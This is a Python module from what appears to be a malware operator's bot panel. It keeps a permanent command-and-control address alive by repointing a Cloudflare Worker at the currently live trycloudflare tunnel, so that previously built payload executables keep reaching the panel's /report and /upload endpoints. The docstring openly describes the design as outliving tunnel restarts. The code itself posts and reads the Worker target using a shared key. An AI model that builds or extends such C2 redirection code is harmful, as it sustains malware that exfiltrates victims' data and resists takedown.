"""A permanent C2 address that outlives every tunnel.

A payload is born with its address: whatever host is glued into the exe at link
time is the only one it will ever call. A quick tunnel (`*.trycloudflare.com`)
dies with its process, so every build made under one is a dead end the moment
the panel restarts, and nothing in the payload can be told otherwise.

A Worker fixes that one layer up. The exe points at the Worker's address
forever; the panel writes the tunnel that is live *right now* into the Worker's
KV storage. Restart the tunnel, repoint the Worker, and builds made weeks ago
wake up on the new backend without being rebuilt.

    exe (permanent) → Worker → live tunnel → panel /report and /upload

The secret is a shared key the Worker checks on every repoint; without it the
endpoint is closed, not open.
"""

from __future__ import annotations

import logging

import aiohttp

from bot.config import Settings
from bot.services import netcheck

log = logging.getLogger("redirect")

TARGET_PATH = "/__target"
TIMEOUT = aiohttp.ClientTimeout(total=15)


def enabled(settings: Settings) -> bool:
    return bool(netcheck.permanent(settings) and settings.c2_redirect_secret)


async def publish(settings: Settings, target: str) -> tuple[bool, str]:
    """Points the permanent address at `target`. Returns (ok, human reason)."""
    base = netcheck.permanent(settings)
    if not base:
        return False, "постоянного адреса нет — задай C2_PUBLIC_URL или /setc2"
    if not settings.c2_redirect_secret:
        return False, "C2_REDIRECT_SECRET пуст — воркер не примет адрес"
    if not target:
        return False, "тоннель не поднят — нечего публиковать"

    try:
        async with aiohttp.ClientSession(timeout=TIMEOUT) as session:
            async with session.post(
                base + TARGET_PATH,
                json={"url": target},
                headers={"x-panel-key": settings.c2_redirect_secret},
            ) as response:
                body = (await response.text())[:160]
                if response.status != 200:
                    return False, f"воркер ответил {response.status}: {body}"
    except (aiohttp.ClientError, OSError) as exc:
        return False, f"воркер недоступен: {exc}"

    log.info("permanent address %s now points at %s", base, target)
    return True, base


async def target_of(settings: Settings) -> str:
    """What the Worker currently forwards to, or "" when it has no target."""
    base = netcheck.permanent(settings)
    if not base:
        return ""
    try:
        async with aiohttp.ClientSession(timeout=TIMEOUT) as session:
            async with session.get(
                base + TARGET_PATH,
                headers={"x-panel-key": settings.c2_redirect_secret},
            ) as response:
                if response.status != 200:
                    return ""
                data = await response.json(content_type=None)
    except (aiohttp.ClientError, OSError, ValueError):
        return ""
    value = data.get("target") if isinstance(data, dict) else None
    return value if isinstance(value, str) else ""
